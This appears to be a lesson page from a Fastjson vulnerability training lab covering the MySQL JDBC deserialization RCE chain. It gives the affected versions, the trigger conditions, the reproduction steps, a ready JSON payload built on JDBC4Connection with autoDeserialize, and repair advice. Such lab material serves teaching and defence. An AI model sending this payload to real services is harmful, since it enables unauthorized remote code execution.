---
id: mysql-jdbc
title: MySQL JDBC Deserialization RCE
category: RCE Chains
navLabel: MySQL JDBC RCE
navOrder: 22
learnOrder: 36
difficulty: Advanced
affected: "Fastjson 1.2.47~1.2.83 (requires mysql 5.1.x)"
dependencies: mysql-connector-java 5.1.11~5.1.48
scenario: mysql-jdbc
businessEndpoint: /app/api/order/query
businessField: orderParams
summary: Using JDBC4Connection's statementInterceptors=ServerStatusDiffInterceptor and autoDeserialize=true, the MySQL server returns malicious serialized objects, causing RCE.
versions: 1.2.47~1.2.83
---

# MySQL JDBC deserialization RCE

## Overview
Through JDBC4Connection's statementInterceptors=ServerStatusDiffInterceptor and autoDeserialize=true, the MySQL server returns malicious serialized objects, causing RCE.

> Applicable version: Fastjson 1.2.47~1.2.83 (mysql 5.1.x required) Dependency: mysql-connector-java 5.1.11~5.1.48

## Principle
- Client connects to fake MySQL server
- statementInterceptors trigger reading of serialized data returned by the server
- Deserialize arbitrary objects (CC chain) when autoDeserialize=true

## Call chain
Click "🔗View call chain" on the upper right to expand it layer by layer: entry → parsing/verification → gadget → sink.

## Trigger conditions
- The target classpath has mysql-connector-java 5.1.x
- Controllable connection parameters
- There is a fake MySQL server providing malicious data

## Reproduction steps
1. Start the fake MySQL server and provide CC serialized data
2. Send JDBC4Connection payload
3. Verify connection logs and command execution

## Payload
```json
{"@type":"com.mysql.jdbc.JDBC4Connection","hostToConnectTo":"127.0.0.1","portToConnectTo":3306,"info":{"user":"x","password":"x","statementInterceptors":"com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor","autoDeserialize":"true"},"databaseToConnectTo":"db","url":""}
```

## Detection and Repair
- Upgrade mysql-connector
- Turn off autoDeserialize
- Limit controllable JDBC connection parameters

## Business scenario binding
- Business endpoint: `/app/api/order/query`
- Injection field: `orderParams`
- Edit this field in "Business Scenario → Personal Center/Order Query" on the right to reproduce.